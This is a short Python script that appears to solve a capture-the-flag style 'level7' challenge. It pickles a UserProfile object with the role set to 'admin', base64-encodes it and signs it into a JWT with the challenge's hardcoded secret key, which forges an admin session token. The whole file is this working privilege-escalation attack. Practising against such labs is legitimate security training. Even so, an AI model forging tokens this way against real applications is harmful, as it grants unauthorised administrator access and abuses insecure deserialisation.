#!/bin/env python3
import pickle
from levels.level7 import UserProfile
import base64
import jwt
import datetime

evil_user = UserProfile(
    email= "evilmailcry",
    username="name",
    role='admin',
    preferences={'theme': 'light', 'lang': 'en'}
)

SECRET7 = 'level7_secret_key_2025_LOL_I_KNOW_YOU_WILL_SEE_THIS'

serialized_bytes = pickle.dumps(evil_user)
serialized_b64 = base64.b64encode(serialized_bytes).decode('utf-8')

payload = {
    'serialized_data': serialized_b64,
    'iat': datetime.datetime.utcnow(),
    'exp': datetime.datetime.utcnow() + datetime.timedelta(hours=24)
}
token = jwt.encode(payload, SECRET7, algorithm='HS256')

print(f"serialized: {serialized_b64}")
print(f"token: {token}")






# serialized = pickle.dumps(minion)
